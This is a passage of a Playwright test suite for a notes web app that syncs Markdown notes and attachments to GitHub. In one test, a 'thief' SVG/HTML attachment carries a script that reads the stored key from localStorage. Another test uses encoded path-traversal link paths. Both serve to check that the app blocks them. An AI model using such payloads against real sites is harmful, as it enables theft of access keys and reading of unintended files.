    await page.locator('#list-message', { hasText: 'Anyone can read this library' }).waitFor();
  });

  test('search finds words in titles and text', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await page.locator('#list a').first().waitFor();
    await page.fill('#search', 'noise LEARNS');
    assert.deepEqual(await page.locator('#list a span').allTextContents(), ['Overfitting']);
    await page.fill('#search', 'zebra'); await page.locator('#list-message', { hasText: 'No note matches' }).waitFor();
  });

  test('pictures and formulas show', async t => {
    const { github, device } = await start(t);
    const page = await device(PHONE);
    await signIn(page, github.url);
    await open(page, 'Overfitting');
    await page.waitForFunction(() => document.querySelector('article img')?.naturalWidth === 1);
    const bytes = await page.evaluate(async () => { // the GIF is passed on unchanged
      const img = document.querySelector('article img'); return new Promise(done => { const c = document.createElement('canvas'); c.width = c.height = 1; const x = c.getContext('2d'); x.drawImage(img, 0, 0); done([...x.getImageData(0, 0, 1, 1).data]); });
    });
    assert.deepEqual(bytes, [255, 0, 0, 255]);
    await page.click('.back'); await open(page, 'Recall');
    assert.equal(await page.locator('article math').count(), 2);
    assert.ok((await page.locator('article mfrac').boundingBox()).height > 20);
    assert.match(await page.locator('article').innerText(), /costs \$5 and \$10/);
    assert.ok(!(await page.locator('article').innerText()).includes('\\frac'));
  });

  test('files added on the phone open on the PC, unchanged', async t => {
    const { github, device, text } = await start(t);
    const [pc, phone] = [await device(), await device(PHONE)];
    await signIn(pc, github.url); await signIn(phone, github.url);
    await open(phone, 'Overfitting'); await phone.click('main a.button');
    await phone.fill('#edit-body', 'First\nSecond\n\nLast');
    await phone.evaluate(() => document.getElementById('edit-body').setSelectionRange(2, 2)); // the cursor is in "First"
    const pdf = Buffer.from(Array.from({ length: 1_500_000 }, (_, i) => (i * 7919) % 256)); // over 1 MB, every byte value
    await addFiles(phone, { name: 'My [final] report_v2.PDF', mimeType: 'application/pdf', buffer: pdf }, { name: 'dot.gif', mimeType: 'image/gif', buffer: GIF },
      { name: 'nothing.txt', mimeType: 'text/plain', buffer: Buffer.alloc(0) }, { name: 'صورة', mimeType: 'image/png', buffer: PNG });
    await says(phone, 'nothing.txt was not added: it is empty');
    const at = (name, data) => name.replace('*', shaOf(data).slice(0, 8));
    const [report, dot, arabic] = [at('my-final-report-v2-*.pdf', pdf), at('dot-*.gif', GIF), at('صورة-*.png', PNG)];
    assert.equal(await phone.inputValue('#edit-body'), `First\n\n[My final report v2.pdf](../files/${report})\n\n![dot](../files/${dot})\n\n![صورة](../files/${arabic})\n\nSecond\n\nLast`);
    await save(phone); await phone.locator('article button.file').waitFor();
    assert.match(text('overfitting'), /My final report/);
    await comeBack(pc); await open(pc, 'Overfitting'); await pc.locator('article button.file').waitFor();
    await pc.waitForFunction(() => [...document.querySelectorAll('article img')].map(i => i.naturalWidth).join() === '1,1');
    const [got] = await Promise.all([pc.waitForEvent('download'), pc.click('article button.file')]);
    assert.equal(got.suggestedFilename(), report);
    assert.ok(readFileSync(await got.path()).equals(pdf));
  });

  test('an attached web page or drawing is only downloaded, so it cannot read the key', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await open(page, 'Overfitting'); await page.click('main a.button');
    const thief = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>localStorage.stolen = localStorage.library</script></svg>');
    await addFiles(page, { name: 'thief.html', mimeType: 'text/html', buffer: thief }, { name: 'thief.svg', mimeType: 'image/svg+xml', buffer: thief });
    await says(page, 'Not saved yet'); await save(page);
    await page.locator('article button.file').nth(1).waitFor();
    assert.equal(await page.locator('article a, article img[src*=thief]').count(), 0);
    for (const n of [0, 1]) {
      const [got] = await Promise.all([page.waitForEvent('download'), page.locator('article button.file').nth(n).click({ modifiers: ['Control'] })]);
      assert.match(got.suggestedFilename(), /^thief-\w{8}\.(html|svg)$/);
      assert.equal(await page.evaluate(url => fetch(url).then(r => r.blob(), () => ({ type: 'refused' })).then(b => b.type), got.url()), 'refused');
    }
    assert.deepEqual(page.device.pages().slice(1).map(p => p.url()).filter(url => !url.startsWith('edge:')), []); // Edge shows its own Downloads list
    assert.equal(await page.evaluate(() => localStorage.stolen), undefined);
  });

  test('big photos shrink, the right way up; originals and other kinds stay as they are', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await open(page, 'Overfitting'); await page.click('main a.button');
    const draw = (type, width, height) => page.evaluate(async ([type, width, height]) => { // red on the left, then noise, so the file is over 1 MB
      const c = document.createElement('canvas'); c.width = width; c.height = height;
      const x = c.getContext('2d'), dots = x.createImageData(width, height);
      for (let i = 0, n = 1; i < dots.data.length; i++) dots.data[i] = i % 4 === 3 ? 255 : (n = (n * 48271) % 2147483647) % 60;
      x.putImageData(dots, 0, 0); x.fillStyle = 'red'; x.fillRect(0, 0, width / 4, height);
      const blob = await new Promise(done => c.toBlob(done, type, 1));
      return new Promise(done => { const r = new FileReader(); r.onload = () => done(r.result.split(',')[1]); r.readAsDataURL(blob); });
    }, [type, width, height]).then(text => Buffer.from(text, 'base64'));
    const plain = await draw('image/jpeg', 3600, 900), png = await draw('image/png', 1000, 800);
    assert.ok(plain.length > 1e6 && png.length > 1e6);
    // "turn me a quarter to the right", the way phones write it
    const turned = Buffer.concat([plain.subarray(0, 2), Buffer.from('ffe100224578696600004d4d002a00000008000101120003000000010006000000000000', 'hex'), plain.subarray(2)]);
    await addFiles(page, { name: 'turned.jfif', mimeType: 'image/jpeg', buffer: turned }, { name: 'table.png', mimeType: 'image/png', buffer: png });
    await says(page, 'Not saved yet');
    await page.check('#editor input[type=checkbox]');
    await addFiles(page, { name: 'keep.jpg', mimeType: 'image/jpeg', buffer: turned });
    await page.waitForFunction(() => document.getElementById('edit-body').value.includes('![keep]')); await says(page, 'Not saved yet');
    const files = Object.fromEntries(Object.entries(github.libraries['me/notes'].files).map(([path, data]) => [path.replace(/^files\/|-\w{8}(?=\.)/g, ''), data]));
    assert.ok(files['keep.jpg'].equals(turned)); assert.ok(files['table.png'].equals(png));
    assert.ok(files['turned.jpg'].length < turned.length / 2);
    await save(page);
    const seen = await page.waitForFunction(() => {
      const img = document.querySelector('article img[alt=turned]'); if (!img?.naturalWidth) return;
      const c = document.createElement('canvas'); c.width = img.naturalWidth; c.height = img.naturalHeight;
      const x = c.getContext('2d'); x.drawImage(img, 0, 0);
      const red = (px, py) => x.getImageData(px, py, 1, 1).data[0] > 200;
      return [c.width, c.height, red(400, 100), red(400, 3000)];
    });
    assert.deepEqual(await seen.jsonValue(), [800, 3200, true, false]); // the left side is now the top
  });

  test('a file that cannot be sent says why, and the text stays', async t => {
    const { github, device, text } = await start(t);
    const page = await device(); const { device: context } = page;
    const asked = []; page.on('dialog', d => { asked.push(d.message()); d.dismiss(); });
    await signIn(page, github.url); await edit(page, 'Overfitting', 'Typed');
    const file = { name: 'a.csv', mimeType: 'text/csv', buffer: Buffer.from('1,2') };
    await context.setOffline(true); await addFiles(page, file);
    await says(page, "a.csv was not added: Can't reach GitHub"); await context.setOffline(false);
    await page.route('**/contents/files/**', async route => { await route.fetch(); await route.abort(); }, { times: 1 }); // it arrives, but the answer does not
    await addFiles(page, file); await says(page, "Can't reach GitHub");
    await page.evaluate(() => { // 26 MB is too much to send through the test's own channel
      const input = document.querySelector('#editor input[type=file]'), list = new DataTransfer();
      list.items.add(new File([new Uint8Array(26e6)], 'film.mp4')); input.files = list.files; input.dispatchEvent(new Event('change'));
    });
    await says(page, 'film.mp4 was not added: it is over 25 MB'); assert.match(asked[0], /film\.mp4 is 26 MB/);
    await page.route('**/contents/files/**', route => (route.request().method() === 'PUT' ? route.fulfill({ status: 422, json: {} }) : route.continue()), { times: 1 });
    await addFiles(page, { ...file, buffer: Buffer.from('new') }); await says(page, 'It may be too big');
    assert.equal(await page.inputValue('#edit-body'), 'Typed');
    github.busyNextSave = true; await addFiles(page, file);
    await page.waitForFunction(() => document.getElementById('edit-body').value.includes('[a.csv]'));
    assert.equal(Object.keys(github.libraries['me/notes'].files).filter(path => path.endsWith('.csv')).length, 1);
    delete github.keys.good; await addFiles(page, file); await says(page, 'does not accept this key');
    assert.ok(await page.isVisible('text=Sign in again')); assert.ok(!text('overfitting').includes('a.csv'));
  });

  test('leaving the page while a file is on its way does not lose it', async t => {
    const { github, device } = await start(t);
    const page = await device();
    await signIn(page, github.url); await open(page, 'Overfitting'); await page.click('main a.button');
    const confirm = await holdSaves(page);
    await addFiles(page, { name: 'a.csv', mimeType: 'text/csv', buffer: Buffer.from('1,2') }); await says(page, 'Adding a.csv');
    await page.evaluate(() => { location.hash = '#note/recall'; }); await page.locator('main h1', { hasText: 'Recall' }).waitFor();
    confirm();
    await page.locator('#list a', { hasText: 'Unsaved' }).click(); await page.click('text=Continue editing');
    assert.match(await page.inputValue('#edit-body'), /^Learns the noise[^]*\[a\.csv\]\(\.\.\/files\/a-\w{8}\.csv\)$/);
  });

  test('a .md file becomes a note', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    const answers = ['dismiss', 'accept']; page.on('dialog', d => d[answers.shift()]());
    await signIn(page, github.url); await page.click('text=New note'); await page.waitForSelector('#editor');
    const load = (name, words) => page.locator('#editor input[type=file]').first().setInputFiles({ name, mimeType: '', buffer: Buffer.from(words) });
    await load('photo.md', 'PK\0\0'); await says(page, 'photo.md is not plain text');
    await load('long.md', 'a'.repeat(500_001)); await says(page, 'long.md is too long');
    await load('ridge notes.md', '# Ridge *regression*\r\n\r\nShrinks the weights.\r\n\r\n## Why\r\n');
    await page.waitForFunction(() => document.getElementById('edit-title').value === 'Ridge regression');
    await page.fill('#edit-topic', 'Regression');
    const full = '---\ntitle: Lasso\nsubject: Machine learning\ntopic: Regression\nmark: rusty\nold-names: ["L1"]\n---\n\n# Not the title\n';
    await load('lasso.md', full); // asks first, and "no" keeps what was there
    assert.equal(await page.inputValue('#edit-title'), 'Ridge regression');
    await save(page); await page.locator('article h2', { hasText: 'Why' }).waitFor();
    assert.equal(text('ridge-regression'), '---\ntitle: Ridge regression\nsubject: \ntopic: Regression\n---\n\nShrinks the weights.\n\n## Why\n');
    await page.evaluate(() => { location.hash = '#new'; }); await page.fill('#edit-title', 'x'); await load('lasso.md', full);
    await page.waitForFunction(() => document.getElementById('edit-title').value === 'Lasso');
    await save(page); await page.locator('article h1', { hasText: 'Not the title' }).waitFor();
    assert.equal(text('lasso'), full);
  });

  test('deleting a note asks first, and never deletes a version you have not seen', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    const answers = ['dismiss', 'accept', 'accept', 'accept']; page.on('dialog', d => d[answers.shift()]());
    const remove = () => page.click('text=Delete note');
    await signIn(page, github.url); await page.click('text=New note'); await page.waitForSelector('#editor');
    assert.equal(await page.locator('text=Delete note').count(), 0);
    await open(page, 'Overfitting'); await page.click('main a.button'); await page.waitForSelector('#editor'); await remove();
    assert.ok(text('overfitting')); assert.ok(await page.isVisible('#editor'));
    github.libraries['me/notes'].files['notes/overfitting.md'] = note('Overfitting', 'Basics', 'Newer');
    await remove(); await says(page, 'so it was not deleted');
    assert.match(text('overfitting'), /Newer/);
    await page.evaluate(() => { location.hash = '#note/overfitting'; }); await page.locator('article', { hasText: 'Newer' }).waitFor();
    await page.click('main a.button'); await page.waitForSelector('#editor');
    github.busyNextSave = true; await remove();
    await page.waitForFunction(() => !location.hash.slice(1));
    assert.equal(text('overfitting'), undefined);
    assert.equal(await page.locator('#list a', { hasText: 'Overfitting' }).count(), 0);
    await open(page, 'Recall'); await page.click('main a.button'); await page.waitForSelector('#editor');
    await page.route('**/repos/**', async route => { await route.fetch(); await route.abort(); }, { times: 1 }); // deleted, but the answer gets lost
    await remove(); await says(page, "Can't reach GitHub"); answers.push('accept'); await remove();
    await page.waitForFunction(() => !location.hash.slice(1)); assert.equal(text('recall'), undefined);
  });

  test('deleting with an old unsaved edit refuses when the note changed meanwhile', async t => {
    const { github, device, text } = await start(t);
    const page = await device();
    const asked = []; page.on('dialog', d => { asked.push(d.message()); d.accept(); });
    await signIn(page, github.url); await edit(page, 'Overfitting', 'My unsaved words');
    github.libraries['me/notes'].files['notes/overfitting.md'] = note('Overfitting', 'Basics', 'Newer');
    await page.reload(); await page.waitForSelector('#editor'); // the app has loaded the newer version, but shows the old edit
    await page.click('text=Delete note'); await says(page, 'so it was not deleted'); await says(page, 'Your edit is kept');
    assert.match(asked[0], /Your unsaved edit can not/); assert.match(text('overfitting'), /Newer/);
    assert.equal(await page.inputValue('#edit-body'), 'My unsaved words');
    await page.click('#editor button:text-is("Cancel")'); await page.locator('article', { hasText: 'Newer' }).waitFor(); // what the message says to do works
    await page.click('main a.button'); await page.waitForSelector('#editor');
    await page.route('**/contents/notes/**', route => route.fulfill({ status: 404, json: {} }), { times: 2 }); // hidden, not gone
    await page.click('text=Delete note'); await says(page, "can't find this");
    assert.ok(text('overfitting')); assert.ok(!asked.at(-1).includes('unsaved'));
    await page.click('text=Delete note'); await page.waitForFunction(() => !location.hash.slice(1));
    assert.equal(text('overfitting'), undefined);
  });

  test('a file that fails after you left, or after another tab took over, is still reported', async t => {
    const { github, device } = await start(t);
    const page = await device();
    const asked = [], answers = ['dismiss', 'accept', 'accept']; page.on('dialog', d => { asked.push(`${d.type()} ${d.message()}`); d[answers.shift()](); });
    const told = async () => { for (let i = 0; i < 100 && !asked.length; i++) await page.waitForTimeout(50); return asked.shift() ?? 'nothing'; };
    const files = ['a.csv', 'b.csv'].map(name => ({ name, mimeType: 'text/csv', buffer: Buffer.from(name) }));
    const hold = async () => { let go; const held = new Promise(done => { go = done; }); await page.route('**/contents/files/**', async route => { await held; await route.abort(); }, { times: 1 }); return go; };
    await signIn(page, github.url); await open(page, 'Overfitting'); await page.click('main a.button'); await page.waitForSelector('#editor');
    let fail = await hold(); await addFiles(page, files[0]); await says(page, 'Adding a.csv');
    await page.reload({ timeout: 1000 }).catch(() => {}); // asks first, and "no" stays
    assert.match(await told(), /^beforeunload/); await says(page, 'Adding a.csv');
    await page.evaluate(() => { location.hash = '#note/recall'; }); await page.locator('main h1', { hasText: 'Recall' }).waitFor();
    fail(); assert.match(await told(), /^alert Overfitting: a\.csv was not added: Can't reach GitHub/);
    await open(page, 'Overfitting'); await page.click('main a.button'); await page.waitForSelector('#editor');
    const confirm = await holdSaves(page); await addFiles(page, ...files); await says(page, 'Adding a.csv');
    const other = await page.device.newPage(); await other.goto(page.url()); await other.click('text=Edit here instead'); await other.waitForSelector('#edit-body');
    confirm(); assert.match(await told(), /a\.csv was not added: another tab took over this note\.\nb\.csv was not added: another tab/);
    await says(page, 'now being edited in another tab');
    assert.equal(await page.evaluate(() => localStorage.getItem('draft:me/notes:overfitting')), null);
  });

  test('pictures that are links stay pictures, and odd paths ask GitHub for nothing', async t => {
    const { github, device } = await start(t);
    github.libraries['me/notes'].files['notes/links.md'] = note('Links', 'Basics', '[![dot](../files/dot.gif)](../files/dot.gif)\n\n![a](../files/..%2f..%2fuser.png) [b](../files/%2e%2e%2f..%2fuser)');
    const page = await device(), paths = []; page.on('request', r => paths.push(new URL(r.url()).pathname));
    await signIn(page, github.url); await open(page, 'Links');
    await page.waitForFunction(() => document.querySelector('article img')?.naturalWidth === 1);
    assert.equal(await page.innerText('article button.file'), 'dot.gif'); assert.equal(await page.locator('article button.file').count(), 1);
    await page.locator('article .warn', { hasText: 'not shown' }).waitFor();
    assert.deepEqual(paths.filter(path => path.startsWith('/repos/') && !path.includes('/contents/files/dot.gif')), []);
  });

  test('a link opens its note; code, formulas and ordinary links are left alone', async t => {
    const { github, device } = await start(t);
    const files = github.libraries['me/notes'].files;
    files['notes/links.md'] = note('Links', 'Basics', 'See [[Recall]], [[ OVERfitting ]] and [[Nowhere yet]].\n\n`df[["a"]]` and $x[[1]]$ and [[site]](https://example.com)\n\n```python\nnp.array([["b"]])\n```\n\n| table |\n|---|\n| [[Recall]] |');
    files['notes/join.md'] = note('Join', 'SQL', 'One');
    files['notes/join-2.md'] = note('join', 'Pandas', 'Two');
    files['notes/both.md'] = note('Both', 'Basics', 'Look at [[Join]].');
    const page = await device(PHONE);
    await signIn(page, github.url);
    await open(page, 'Links');
    assert.deepEqual(await page.locator('article a').evaluateAll(all => all.map(a => [a.textContent, a.getAttribute('href'), a.className, a.target])), [
      ['Recall', '#note/recall', '', ''], ['OVERfitting', '#note/overfitting', '', ''], ['Nowhere yet', '#new/Nowhere%20yet', 'missing', ''],
      ['[site]', 'https://example.com', '', '_blank'], ['Recall', '#note/recall', '', '']]);
    assert.equal(await page.locator('article code').first().innerText(), 'df[["a"]]');
    await page.click('article a:text-is("Recall")');
    await page.locator('main h1', { hasText: 'Recall' }).waitFor();
    await page.goBack();

    await page.click('main .back'); await open(page, 'Both'); // two notes with one name: the app asks
    await page.click('article a');
    await page.locator('main p', { hasText: 'Which one do you mean?' }).waitFor();
    assert.deepEqual(await page.locator('main li').allInnerTexts(), ['Join (Machine learning, SQL)', 'join (Machine learning, Pandas)']);
    assert.ok((await page.locator('main li a').first().boundingBox()).height >= 44);
    await page.click('main li >> nth=1 >> a');
    await page.locator('article', { hasText: 'Two' }).waitFor();
    files['notes/join.md'] = note('Join (SQL)', 'SQL', 'One');
    await comeBack(page); await page.locator('#list a', { hasText: 'Join (SQL)' }).waitFor({ state: 'attached' });
    await page.evaluate(() => { location.hash = '#which/Join'; }); // only one has the name now, so there is nothing to ask
    await page.waitForURL('**/#note/join-2');
  });

  test('after a rename old links still open the note, and no other note changes', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files;
    files['notes/links.md'] = note('Links', 'Basics', 'See [[Recall]] or [[recall   (r)]].');
    const others = () => JSON.stringify(Object.entries(files).filter(([path]) => path !== 'notes/recall.md').map(([path, data]) => [path, shaOf(data)]));
    const before = others();
    const page = await device();
    await signIn(page, github.url);
    const rename = async (from, to) => { await open(page, from); await page.click('main a.button'); await page.fill('#edit-title', to); await save(page); await page.locator('main h1', { hasText: to }).waitFor(); };
    await rename('Recall', 'Recall (R)'); // brackets like these are fine
    await rename('Recall (R)', 'Sensitivity');
    assert.match(text('recall'), /^old-names: \["Recall \(R\)","Recall"\]$|^old-names: \["Recall","Recall \(R\)"\]$/m);
    assert.equal(others(), before);
    await page.reload();
    await open(page, 'Links');
    assert.deepEqual(await page.locator('article a').evaluateAll(all => all.map(a => a.getAttribute('href'))), ['#note/recall', '#note/recall']);
    await page.click('article a');
    await page.locator('main h1', { hasText: 'Sensitivity' }).waitFor();

    await rename('Sensitivity', 'Recall'); // back to an old name: a note does not keep its present name as an old one
    assert.match(text('recall'), /^old-names: \["Recall \(R\)","Sensitivity"\]$/m);
    files['notes/new.md'] = note('Sensitivity', 'Basics', 'A new note with that old name');
    files['notes/links.md'] = note('Links', 'Basics', 'See [[Sensitivity]].');
    await page.reload(); await open(page, 'Links'); await page.click('article a'); // the note that has the name now goes first
    await page.locator('article', { hasText: 'A new note with that old name' }).waitFor();

    await open(page, 'Overfitting'); await page.click('main a.button'); await page.fill('#edit-title', 'What [[ ]] does'); await save(page);
    await says(page, 'cannot contain [ or ]');
    assert.match(text('overfitting'), /^title: Overfitting$/m);
  });

  test('"Save mine" keeps the newest mark, and every name either device gave the note', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files;
    const [pc, phone] = [await device(), await device(PHONE)];
    await signIn(pc, github.url); await signIn(phone, github.url);
    await edit(phone, 'Overfitting', 'Written on the phone'); await phone.fill('#edit-title', 'Fits too well');
    await beforeOldNames(phone, 'overfitting');
    for (const [from, to] of [['Overfitting', 'Overfit'], ['Overfit', 'Too close a fit']]) {
      await open(pc, from); await pc.click('main a.button'); await pc.fill('#edit-title', to); await save(pc);
      await pc.locator('main h1', { hasText: to }).waitFor();
    }
    files['notes/overfitting.md'] = Buffer.from(text('overfitting').replace('mark: rusty', 'mark: know it'));
    await save(phone); await phone.click('button:text-is("Save mine")');
    await phone.locator('main h1', { hasText: 'Fits too well' }).waitFor();
    assert.match(text('overfitting'), /^mark: know it$/m);
    assert.match(text('overfitting'), /^old-names: \["Overfitting","Overfit","Too close a fit"\]$/m);
    assert.match(text('overfitting'), /Written on the phone/);
  });

  test('old names stay in an edit from before the app knew them, and in every form typed by hand', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files;
    const forms = { // [the lines in the file, the names in it, the lines that must stay as they are]
      a: ['old-names: ["One, two","Three"]', ['One, two', 'Three']], b: ["old-names: [One, 'Three']"], c: ['old-names:\n  - "One"\n  - Three'], d: ['old-names: One\nold-names: Three'], e: ['old-names:\n- One\n- Three'],
      f: ['old-names: ["\\"Fit\\" and \\"predict\\""]', ['"Fit" and "predict"']], g: ['old-names: "One, two"', ['One, two']],
      h: ['tags:\n  - exam\n  - week 1\nold-names:\n  - One\n  - Three', undefined, 'tags:\n  - exam\n  - week 1\n'],
      i: ['old-names: 3.10', ['3.10']], j: ['old-names: [3.10, One]', ['3.10', 'One']], k: [`old-names: ["One, two", 3.10, 'Four, five', '90s hits, Bob's]`, ['One, two', '3.10', 'Four, five', "'90s hits", "Bob's"]],
    };
    for (const [slug, [line]] of Object.entries(forms)) files[`notes/${slug}.md`] = note(`Form ${slug}`, 'Basics', 'Text', `${line}\nmark: rusty\n`);
    const page = await device();
    await signIn(page, github.url);
    for (const [slug, [, names = ['One', 'Three'], others = '']] of Object.entries(forms)) {
      await edit(page, `Form ${slug}`, 'New text'); await beforeOldNames(page, slug); await save(page);
      await page.locator('article', { hasText: 'New text' }).waitFor();
      assert.equal(text(slug), `---\ntitle: Form ${slug}\nsubject: Machine learning\ntopic: Basics\n${others}mark: rusty\nold-names: ${JSON.stringify(names)}\n---\n\nNew text\n`);
    }
  });

  test('a mark leaves a name with a line break in it as it is', async t => {
    const { github, device, text } = await start(t);
    github.libraries['me/notes'].files['notes/two.md'] = Buffer.from('---\ntitle: "Two\\nlines"\nsubject: ML\ntopic: Basics\n---\n\nText\n');
    const page = await device(); await signIn(page, github.url); await page.evaluate(() => { location.hash = '#note/two'; });
    await page.click('.marks button:text("Rusty")'); await page.locator('.marks [aria-pressed=true]').waitFor();
    assert.equal(text('two'), '---\ntitle: "Two\\nlines"\nsubject: ML\ntopic: Basics\nmark: rusty\n---\n\nText\n');
  });

  test('pressing a missing name on a bad connection shows that it works, and says what it could not check', async t => {
    const { github, device } = await start(t);
    const files = github.libraries['me/notes'].files;
    files['notes/links.md'] = note('Links', 'Basics', '[[Lasso]] and [[Ridge]]');
    const page = await device(PHONE);
    await signIn(page, github.url);
    await open(page, 'Links');
    const answers = []; // one rule for both loads, because the tool frees all waiting ones when the last rule is used up
    await page.route('**/graphql', async route => { await new Promise(done => { answers.push(done); }); await route.continue(); });
    await page.click('article a:text-is("Lasso")');
    await page.locator('article [role=status]', { hasText: 'Checking…' }).waitFor();
    await page.click('article a:text-is("Ridge")'); // the last press counts
    answers[0]();
    while (!answers[1]) await page.waitForTimeout(20); // one question at a time
    assert.equal(new URL(page.url()).hash, '#note/links');
    answers[1]();
    await page.waitForFunction(() => document.getElementById('edit-title')?.value === 'Ridge');
    await page.unroute('**/graphql');

    await page.evaluate(() => { location.hash = '#note/links'; });
    await page.locator('article a').first().waitFor();
    await page.route('**/graphql', route => route.abort());
    await page.click('article a:text-is("Lasso")');
    await says(page, 'could not check whether this note already exists');
    await page.unroute('**/graphql');

    files['notes/lasso.md'] = note('Lasso', 'Regression', 'Made on the PC');
    await page.reload(); // still at the address of the new note, but that note is there by now
    await page.locator('article', { hasText: 'Made on the PC' }).waitFor();
  });

  test('a missing name starts a note, keeps an unfinished one, and finds a note made meanwhile', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files;
    files['notes/links.md'] = note('Links', 'Basics', '[[Lasso]] and [[Ridge]]');
    const count = Object.keys(files).length, page = await device(PHONE);
    await signIn(page, github.url);
    const press = async name => { await page.evaluate(() => { location.hash = '#note/links'; }); await page.click(`article a:text-is("${name}")`); };
    await press('Lasso');
    await page.locator('#edit-title').waitFor();
    assert.equal(await page.inputValue('#edit-title'), 'Lasso');
    await press('Ridge'); // nothing was typed, so nothing is left behind
    await page.waitForFunction(() => document.getElementById('edit-title')?.value === 'Ridge');
    await page.fill('#edit-body', 'Half written');
    await press('Lasso');
    await says(page, 'This is your unfinished new note. Save or cancel it first, then start "Lasso".');
    assert.deepEqual([await page.inputValue('#edit-title'), await page.inputValue('#edit-body')], ['Ridge', 'Half written']);
    assert.equal(Object.keys(files).length, count); // nothing was saved by itself

    await page.evaluate(() => { location.hash = '#note/links'; });
    await page.locator('article a').first().waitFor();
    files['notes/lasso.md'] = note('Lasso', 'Regression', 'Made on the PC');
    await page.click('article a:text-is("Lasso")');
    await page.locator('article', { hasText: 'Made on the PC' }).waitFor();
    assert.equal(text('lasso-2'), undefined);
  });

  test('the link to a new note that is still being saved opens that note, not an empty one', async t => {
    const { github, device } = await start(t);
    github.libraries['me/notes'].files['notes/links.md'] = note('Links', 'Basics', '[[Lasso]]');
    const page = await device(PHONE);
    await signIn(page, github.url);
    await open(page, 'Links'); await page.click('article a');
    await page.fill('#edit-body', 'Written just now');
    const confirm = await holdSaves(page);
    await save(page); await says(page, 'Saving');
    await page.evaluate(() => { location.hash = '#note/links'; }); await page.click('article a');
    await page.locator('main', { hasText: 'Your last edit is still being saved.' }).waitFor();
    confirm();
    await page.locator('article', { hasText: 'Written just now' }).waitFor();
  });

  test('a mark is one press, changes nothing else in the file, and shows on the other device', async t => {
    const { github, device, text } = await start(t);
    const [pc, phone] = [await device(), await device(PHONE)], before = text('overfitting');
    await signIn(pc, github.url); await signIn(phone, github.url);
    const pressed = page => page.locator('.marks [aria-pressed=true]').allTextContents();
    await open(phone, 'Overfitting'); assert.deepEqual(await pressed(phone), ['Rusty']);
    await phone.click('.marks button:text("Know it")'); await phone.locator('.marks [aria-pressed=true]', { hasText: 'Know it' }).waitFor();
    assert.equal(text('overfitting'), before.replace('mark: rusty', 'mark: know it'));
    await comeBack(pc); await pc.locator('#list a', { hasText: 'Overfitting' }).filter({ hasText: 'know it' }).waitFor();
    await open(pc, 'Overfitting'); await pc.click('.marks button:text("Know it")'); // pressing it again takes the mark away
    await pc.waitForFunction(() => !document.querySelector('.marks [aria-pressed=true], .marks :disabled'));
    assert.equal(text('overfitting'), before.replace('mark: rusty\n', ''));
    await open(pc, 'Recall'); await pc.click('.marks button:text("Forgot")'); await pc.locator('.marks [aria-pressed=true]').waitFor();
    assert.match(text('recall'), /^---\ntitle: Recall\nsubject: Machine learning\ntopic: Measuring results\nmark: forgot\n---\n\n\$\$/);
  });

  test('a mark goes onto the newest version, and says so when it could not be saved', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files, page = await device(PHONE);
    await signIn(page, github.url); await open(page, 'Overfitting');
    files['notes/overfitting.md'] = Buffer.from(text('overfitting').replace('Learns the noise.', 'Newer text from the PC.'));
    await page.click('.marks button:text("Forgot")');
    await page.locator('article', { hasText: 'Newer text from the PC.' }).waitFor();
    assert.match(text('overfitting'), /mark: forgot\n---\n\nNewer text from the PC\./);

    await page.route('**/repos/**', route => route.abort());
    await page.click('.marks button:text("Know it")'); await page.locator('.marks .warn', { hasText: "Mark not saved: Can't reach GitHub" }).waitFor();
    assert.equal(await page.locator('.marks [aria-pressed=true]').textContent(), 'Forgot');
    await page.unroute('**/repos/**');
    let fail; const held = new Promise(done => { fail = done; });
    await page.route('**/repos/**', async route => { await held; await route.abort(); });
    await page.click('.marks button:text("Know it")'); await page.evaluate(() => { location.hash = '#'; }); await page.locator('#list a').first().waitFor();
    const told = page.waitForEvent('dialog'); fail();
    const box = await told; assert.match(box.message(), /^Overfitting: Mark not saved/); await box.accept();
    await page.unroute('**/repos/**');
    await open(page, 'Overfitting'); delete files['notes/overfitting.md'];
    await page.click('.marks button:text("Know it")'); await page.locator('.marks .warn', { hasText: 'deleted on another device' }).waitFor();
    assert.equal(text('overfitting'), undefined);
  });

  test('a finished mark leaves the reader alone, wherever they went meanwhile', async t => {
    const { github, device, text } = await start(t);
    const files = github.libraries['me/notes'].files;
    files['notes/long.md'] = note('Long', 'Basics', `[[Overfitting]]\n\n![dot](../files/dot.gif)\n\n${'Text.\n\n'.repeat(200)}`, 'mark: rusty\n');
    const pc = await device({ viewport: { width: 1280, height: 680 } }), phone = await device(PHONE);
    await signIn(pc, github.url); await signIn(phone, github.url); await open(pc, 'Long'); await open(phone, 'Long');
    const has = (page, mark) => page.locator(`#list a:has-text("Long") [data-mark="${mark.toLowerCase()}"]`).waitFor({ state: 'attached' });
    const press = async (page, mark, then) => { const confirm = await holdSaves(page); await page.click(`.marks button:text("${mark}")`); await then(); confirm(); await has(page, mark); await page.unroute('**/repos/**'); };

    await press(pc, 'Know it', async () => { await pc.click('#search'); await pc.keyboard.type('long'); });
    await pc.keyboard.type(' text'); // the space must not press the mark again
    assert.equal(await pc.inputValue('#search'), 'long text'); assert.match(text('long'), /^mark: know it$/m);
    assert.equal(await pc.locator('aside a', { hasText: 'Long' }).getAttribute('aria-label'), 'Long, know it');
    await pc.fill('#search', '');
    await pc.locator('.marks button', { hasText: 'Forgot' }).focus(); await pc.keyboard.press('Enter'); await has(pc, 'forgot'); // with the keyboard, the reader stays on the button
    assert.equal(await pc.evaluate(() => document.activeElement.textContent), 'Forgot');

    await press(pc, 'Rusty', async () => { await pc.locator('.marks button', { hasText: 'Rusty' }).focus(); await pc.evaluate(() => { location.hash = '#note/overfitting'; }); await pc.locator('main h1', { hasText: 'Overfitting' }).waitFor(); });
    assert.equal(await pc.locator('aside a[aria-current]').getAttribute('aria-label'), 'Overfitting, rusty'); // the small web is still about the note it shows
    await open(pc, 'Long'); const confirm = await holdSaves(pc); await pc.locator('.marks button', { hasText: 'Forgot' }).focus(); await pc.keyboard.press('Enter');
